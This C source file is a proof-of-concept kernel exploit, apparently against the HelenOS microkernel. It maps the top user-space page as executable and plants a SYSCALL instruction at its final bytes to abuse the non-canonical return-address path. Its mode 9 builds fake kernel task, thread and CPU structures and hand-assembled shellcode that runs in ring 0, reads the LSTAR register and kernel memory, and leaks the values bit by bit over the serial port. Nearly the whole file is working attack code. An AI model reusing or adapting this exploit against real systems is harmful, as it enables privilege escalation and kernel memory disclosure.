#include <stdlib.h>
#include <stdint.h>
#include <mem.h>
#include <errno.h>
#include <as.h>
#include <abi/syscall.h>
#include <abi/log.h>
#include <io/klog.h>
#include <stdio.h>

#ifndef POC_MODE
#define POC_MODE 9
#endif
static int poc_mode = 1;

#ifndef AS_AREA_CACHEABLE
#define AS_AREA_CACHEABLE 0u
#endif

#define PAGE     UINT64_C(0x1000)
#define TOP_PAGE UINT64_C(0x7ffffffff000)
#define TOP_BASE UINT64_C(0x7fffff000000)
#define LAST2    (TOP_PAGE + 0xffe)
#define PREV2    (TOP_PAGE - 2)
#define CANON    UINT64_C(0x400000000000)
#define UNMAPPED UINT64_C(0x700000000000)

static void msg(const char *s) { klog_write(LVL_ERROR, s, str_size(s)); }

static void plant(uintptr_t at)
{
	((uint8_t *)at)[0] = 0x0f;
	((uint8_t *)at)[1] = 0x05;
}

static void trigger(uintptr_t newrsp, uintptr_t cont, uintptr_t tgt)
{
	register uintptr_t a __asm__("r8") = newrsp;
	register uintptr_t b __asm__("r9") = cont;
	register uintptr_t c __asm__("r10") = tgt;

	__asm__ volatile(
	    "movq %0, %%rsp\n\t"
	    "pushq %1\n\t"
	    "movq %3, %%rax\n\t"
	    "jmpq *%2\n\t"
	    :: "r"(a), "r"(b), "r"(c), "i"(SYS_TASK_GET_ID)
	    : "rax", "memory");
}

static void trigger_np(uintptr_t newrsp, uintptr_t tgt)
{
	register uintptr_t a __asm__("r8") = newrsp;
	register uintptr_t c __asm__("r10") = tgt;

	__asm__ volatile(
	    "movq %0, %%rsp\n\t"
	    "movabsq $0x800000000000, %%r11\n\t"
	    "pushq %%r11\n\t"
	    "movq %2, %%rax\n\t"
	    "jmpq *%1\n\t"
	    :: "r"(a), "r"(c), "i"(SYS_TASK_GET_ID)
	    : "rax", "r11", "memory");
}

static volatile uint64_t leak_val, leak_val2;
static volatile uint64_t g_pst;
static volatile int armed;

static void ring0_back(void)
{
	__asm__ volatile ("hlt");
	for (;;)
		__asm__ volatile ("pause");
}


static void v0_cont(void)
{
	msg("POC: V0 OK (trampoline)\n");
	exit(0);
}

int main(int argc, char *argv[])
{
    if (argc > 1 && argv[1][0] >= '0' && argv[1][0] <= '9') {
        poc_mode = argv[1][0] - '0';
    }
	uintptr_t rsp;
	uintptr_t sp_ref = 0;
	uintptr_t tgt;
	unsigned int f = AS_AREA_READ | AS_AREA_WRITE | AS_AREA_EXEC |
	    AS_AREA_CACHEABLE;
	errno_t rc;

	KLOG_PRINTF(LVL_ERROR, "POC: start mode=%d top=%#llx\n",
	    poc_mode, (unsigned long long)TOP_PAGE);

	rc = as_area_change_flags((void *)TOP_PAGE, f);
	if (rc != EOK)
		rc = as_area_change_flags((void *)TOP_BASE, f);
	KLOG_PRINTF(LVL_ERROR, "POC: give_exec=%d\n", (int)rc);
	if (rc != EOK) {
		msg("POC: cannot set exec, stop\n");
		return 1;
	}

	if (poc_mode == 0) {
		plant(PREV2);
		((uint8_t *)TOP_PAGE)[0] = 0x31;
		((uint8_t *)TOP_PAGE)[1] = 0xc0;
		((uint8_t *)TOP_PAGE)[2] = 0xc3;
		trigger((uintptr_t)&sp_ref - 0x2000, (uintptr_t)&v0_cont, PREV2);
		return 0;
	}

	if (poc_mode == 3) {
		void *p = as_area_create((void *)TOP_PAGE, PAGE,
		    AS_AREA_READ | AS_AREA_WRITE, NULL);
		int is_free = (p != AS_AREA_ANY && p != NULL);
		KLOG_PRINTF(LVL_ERROR, "POC: V3 create -> %p top_page=%s\n",
		    p, is_free ? "FREE" : "FULL");
	}

	if (poc_mode == 4) {
        	void *p4 = as_area_create((void *)CANON, PAGE,
        	    AS_AREA_READ | AS_AREA_WRITE, NULL);
                if (p4 == AS_AREA_ANY || p4 == NULL) {
                        msg("POC: mode4 create FAIL\n");
                        return 1;
                }
        	rc = as_area_change_flags((void *)CANON, f);
        	KLOG_PRINTF(LVL_ERROR, "POC: mode4 flags=%d target_rip=%#llx\n",
        	    (int)rc, (unsigned long long)(CANON + 0x1000));
        	plant(CANON + 0xffe);
        	trigger(((uintptr_t)&sp_ref) - 0x2000, 0, CANON + 0xffe);
        	return 0;
        }

	if (poc_mode >= 7) {
		uintptr_t base = 0x7fffffffc000UL;
		uintptr_t t = base + 0x100, k = base + 0x200, c = base + 0x300;
		volatile uint8_t *pt = (volatile uint8_t *)(base - 0x2000);
		unsigned i;
		for (i = 0; i < 0x4000; i += 0x100)
			pt[i] = 0;
		*(uint64_t *)(base + 16) = t;
		*(uint64_t *)(base + 24) = k;
		*(uint64_t *)(base + 32) = c;
		*(uint64_t *)(base + 40) = 0;
		*(uint32_t *)(base + 48) = 0xfacefeed;
		*(uint64_t *)(k + 1112) = 1;
		*(uint64_t *)(k + 1120) = 0;
		*(uint64_t *)(c + 1440) = 0;
		plant(LAST2);
		if (poc_mode == 8) {
			uintptr_t b = base + 0x400;
			*(uint64_t *)(k + 1120) = 8;
			*(uint64_t *)(k + 1128) = b;
			*(uint64_t *)(c + 1424) = (k + 1112) - 104;
			for (i = 0; i < 16; i++)
				*(uint8_t *)(b + i) = 0xAA;
		}
		if (poc_mode == 9) {
			uint8_t sc[2048];
			uint8_t *d = (uint8_t *)(base + 0x400);
			uintptr_t sca = base + 0x600;
			uintptr_t ret = (uintptr_t)&ring0_back;
			uintptr_t pb = 0x10000000UL, pst, rs, pt2;
			void *p = as_area_create((void *)pb, 4 * PAGE,
			    AS_AREA_READ | AS_AREA_WRITE, NULL);
			int n = 0;

			if (p == AS_AREA_ANY || p == NULL) {
				msg("POC: mode9 pst FAIL\n");
				return 1;
			}
			for (int qi = 0; qi < 0x4000; qi += 0x100)
				*(volatile uint8_t *)(pb + qi) = 0;
			pst = pb + 0x3000;
			rs = pb + 0x3ff0;
			pt2 = pb + 0x2400;
			g_pst = pst;

			/* fill the fake task_t field with a pointer to itself */
			for (int zi = 0; zi < 0x400; zi += 8)
				*(uint64_t *)(k + zi) = k;
			/* same for the fake thread_t, its task field is k */
			for (int zi = 0; zi < 0x100; zi += 8)
				*(uint64_t *)(pt2 + zi) = pt2;
			*(uint64_t *)(pt2 + 0x10) = k;
			/* thread->task for the #GP path as well */
			*(uint64_t *)(t + 0x10) = k;

			/* fake current_t at both possible CURRENT bases */
			for (int ci = 0; ci < 2; ci++) {
				uintptr_t cb = pb + (ci ? 0x2000 : 0);
				*(uint64_t *)(cb + 16) = pt2;
				*(uint64_t *)(cb + 24) = k;
				*(uint64_t *)(cb + 32) = c;
				*(uint64_t *)(cb + 40) = 0;
				*(uint32_t *)(cb + 48) = 0xfacefeed;
			}

			*(uint64_t *)(k + 1120) = 64;
			*(uint64_t *)(k + 1128) = (uint64_t)d;
			*(uint64_t *)(c + 1424) = 0xffffffff8017e9b0UL;
			*(uint64_t *)d = sca;
			KLOG_PRINTF(LVL_ERROR, "POC: pst=%p rs=%#lx sca=%#lx\n",
			    p, (unsigned long)rs, (unsigned long)sca);

			sc[n++] = 0x48; sc[n++] = 0xBC;
			memcpy(sc + n, &rs, 8); n += 8;
			sc[n++] = 0xB9; sc[n++] = 0x82;
			sc[n++] = 0; sc[n++] = 0; sc[n++] = 0xC0;
			sc[n++] = 0x0F; sc[n++] = 0x32;
			sc[n++] = 0x48; sc[n++] = 0xC1; sc[n++] = 0xE2; sc[n++] = 0x20;
			sc[n++] = 0x48; sc[n++] = 0x09; sc[n++] = 0xD0;
			sc[n++] = 0x48; sc[n++] = 0xA3;
			memcpy(sc + n, &pst, 8); n += 8;
			/* second read: 8 bytes from the kernel address LSTAR points at */
			sc[n++] = 0x48; sc[n++] = 0x8B; sc[n++] = 0x18;
			sc[n++] = 0x48; sc[n++] = 0x89; sc[n++] = 0x1C; sc[n++] = 0x25;
			{ uint32_t lo = (uint32_t)(pst + 8); memcpy(sc + n, &lo, 4); n += 4; }
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0xB0; sc[n++] = 0x3F;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xF8; sc[n++] = 0x03;
			sc[n++] = 0xEE;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			/* bit dump: 8 bits */
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0xF6; sc[n++] = 0xC3; sc[n++] = 0x80;
			sc[n++] = 0x74; sc[n++] = 0x04;
			sc[n++] = 0xB0; sc[n++] = 0x31;
			sc[n++] = 0xEB; sc[n++] = 0x02;
			sc[n++] = 0xB0; sc[n++] = 0x30;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xF8; sc[n++] = 0x03;
			sc[n++] = 0xEE;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0xF6; sc[n++] = 0xC3; sc[n++] = 0x40;
			sc[n++] = 0x74; sc[n++] = 0x04;
			sc[n++] = 0xB0; sc[n++] = 0x31;
			sc[n++] = 0xEB; sc[n++] = 0x02;
			sc[n++] = 0xB0; sc[n++] = 0x30;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xF8; sc[n++] = 0x03;
			sc[n++] = 0xEE;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0xF6; sc[n++] = 0xC3; sc[n++] = 0x20;
			sc[n++] = 0x74; sc[n++] = 0x04;
			sc[n++] = 0xB0; sc[n++] = 0x31;
			sc[n++] = 0xEB; sc[n++] = 0x02;
			sc[n++] = 0xB0; sc[n++] = 0x30;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xF8; sc[n++] = 0x03;
			sc[n++] = 0xEE;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0xF6; sc[n++] = 0xC3; sc[n++] = 0x10;
			sc[n++] = 0x74; sc[n++] = 0x04;
			sc[n++] = 0xB0; sc[n++] = 0x31;
			sc[n++] = 0xEB; sc[n++] = 0x02;
			sc[n++] = 0xB0; sc[n++] = 0x30;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xF8; sc[n++] = 0x03;
			sc[n++] = 0xEE;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0xF6; sc[n++] = 0xC3; sc[n++] = 0x08;
			sc[n++] = 0x74; sc[n++] = 0x04;
			sc[n++] = 0xB0; sc[n++] = 0x31;
			sc[n++] = 0xEB; sc[n++] = 0x02;
			sc[n++] = 0xB0; sc[n++] = 0x30;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xF8; sc[n++] = 0x03;
			sc[n++] = 0xEE;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0xF6; sc[n++] = 0xC3; sc[n++] = 0x04;
			sc[n++] = 0x74; sc[n++] = 0x04;
			sc[n++] = 0xB0; sc[n++] = 0x31;
			sc[n++] = 0xEB; sc[n++] = 0x02;
			sc[n++] = 0xB0; sc[n++] = 0x30;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xF8; sc[n++] = 0x03;
			sc[n++] = 0xEE;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0xF6; sc[n++] = 0xC3; sc[n++] = 0x02;
			sc[n++] = 0x74; sc[n++] = 0x04;
			sc[n++] = 0xB0; sc[n++] = 0x31;
			sc[n++] = 0xEB; sc[n++] = 0x02;
			sc[n++] = 0xB0; sc[n++] = 0x30;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xF8; sc[n++] = 0x03;
			sc[n++] = 0xEE;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0xF6; sc[n++] = 0xC3; sc[n++] = 0x01;
			sc[n++] = 0x74; sc[n++] = 0x04;
			sc[n++] = 0xB0; sc[n++] = 0x31;
			sc[n++] = 0xEB; sc[n++] = 0x02;
			sc[n++] = 0xB0; sc[n++] = 0x30;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xF8; sc[n++] = 0x03;
			sc[n++] = 0xEE;
			sc[n++] = 0xF6; sc[n++] = 0xC3; sc[n++] = 0x08;
			sc[n++] = 0x75; sc[n++] = 0x12;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0xB0; sc[n++] = 0x30;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xF8; sc[n++] = 0x03;
			sc[n++] = 0xEE;
			sc[n++] = 0xEB; sc[n++] = 0x10;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0xB0; sc[n++] = 0x31;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xF8; sc[n++] = 0x03;
			sc[n++] = 0xEE;
			sc[n++] = 0xF6; sc[n++] = 0xC3; sc[n++] = 0x04;
			sc[n++] = 0x75; sc[n++] = 0x12;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0xB0; sc[n++] = 0x30;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xF8; sc[n++] = 0x03;
			sc[n++] = 0xEE;
			sc[n++] = 0xEB; sc[n++] = 0x10;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0xB0; sc[n++] = 0x31;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xF8; sc[n++] = 0x03;
			sc[n++] = 0xEE;
			sc[n++] = 0xF6; sc[n++] = 0xC3; sc[n++] = 0x02;
			sc[n++] = 0x75; sc[n++] = 0x12;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0xB0; sc[n++] = 0x30;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xF8; sc[n++] = 0x03;
			sc[n++] = 0xEE;
			sc[n++] = 0xEB; sc[n++] = 0x10;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0xB0; sc[n++] = 0x31;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xF8; sc[n++] = 0x03;
			sc[n++] = 0xEE;
			sc[n++] = 0xF6; sc[n++] = 0xC3; sc[n++] = 0x01;
			sc[n++] = 0x75; sc[n++] = 0x12;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0xB0; sc[n++] = 0x30;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xF8; sc[n++] = 0x03;
			sc[n++] = 0xEE;
			sc[n++] = 0xEB; sc[n++] = 0x10;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC; sc[n++] = 0xA8; sc[n++] = 0x20; sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0xB0; sc[n++] = 0x31;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xF8; sc[n++] = 0x03;
			sc[n++] = 0xEE;
			/* wait for LSR, then pick K/N, then out */
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xFD; sc[n++] = 0x03;
			sc[n++] = 0xEC;
			sc[n++] = 0xA8; sc[n++] = 0x20;
			sc[n++] = 0x74; sc[n++] = 0xF9;
			sc[n++] = 0x48; sc[n++] = 0x89; sc[n++] = 0xC6;
			sc[n++] = 0x48; sc[n++] = 0xC1; sc[n++] = 0xEE; sc[n++] = 0x20;
			sc[n++] = 0x81; sc[n++] = 0xFE;
			sc[n++] = 0xFF; sc[n++] = 0xFF; sc[n++] = 0xFF; sc[n++] = 0xFF;
			sc[n++] = 0x75; sc[n++] = 0x04;
			sc[n++] = 0xB0; sc[n++] = 0x4B;
			sc[n++] = 0xEB; sc[n++] = 0x02;
			sc[n++] = 0xB0; sc[n++] = 0x4E;
			sc[n++] = 0x66; sc[n++] = 0xBA; sc[n++] = 0xF8; sc[n++] = 0x03;
			sc[n++] = 0xEE;
			sc[n++] = 0x48; sc[n++] = 0xB9;
			memcpy(sc + n, &ret, 8); n += 8;
			sc[n++] = 0x49; sc[n++] = 0xBB;
			sc[n++] = 0x02; sc[n++] = 0x02;
			for (int z = 0; z < 6; z++)
				sc[n++] = 0;
			sc[n++] = 0x0F; sc[n++] = 0x07;

			memcpy((void *)sca, sc, n);
			{ char hb[700]; int z;
			  const char *hx = "0123456789abcdef";
			    for (z = 0; z < 300 && z < n; z++) { hb[z * 2] = hx[sc[z] >> 4]; hb[z * 2 + 1] = hx[sc[z] & 0xF]; }
			    hb[z * 2] = 0; KLOG_PRINTF(LVL_ERROR, "SC: %s\n", hb); }
			KLOG_PRINTF(LVL_ERROR, "POC: mode9 n=%d\n", n);
		}
		KLOG_PRINTF(LVL_ERROR, "POC: mode7 cur=%#lx tsk=%#lx cpu=%#lx\n",
		    (unsigned long)base, (unsigned long)k, (unsigned long)c);
		if (!armed) {
			armed = 1;
			trigger_np(base + 0x1f00, LAST2);
			msg("POC: SYSCALL RETURNED (canonical)\n");
		}
		return 0;
	}

        tgt = LAST2;
	plant(tgt);
	rsp = ((uintptr_t)&sp_ref) - 0x2000;
	{
		volatile uint8_t *pt = (volatile uint8_t *)(rsp - 0x2000);
		unsigned i;
		for (i = 0; i < 0x2000; i += 0x100)
			pt[i] = 0;
	}
	KLOG_PRINTF(LVL_ERROR, "POC: target_rip=%#llx rsp=%#llx\n",
	    (unsigned long long)(tgt + 2), (unsigned long long)rsp);

	if (poc_mode == 1) {
		trigger(rsp, (uintptr_t)0x800000000000UL, tgt);
		return 0;
	}

	if (poc_mode == 2) {
		trigger_np(UNMAPPED, tgt);
		return 0;
	}

	trigger(rsp, 0, tgt);

	msg("POC: returned, unexpected\n");
	return 0;
}
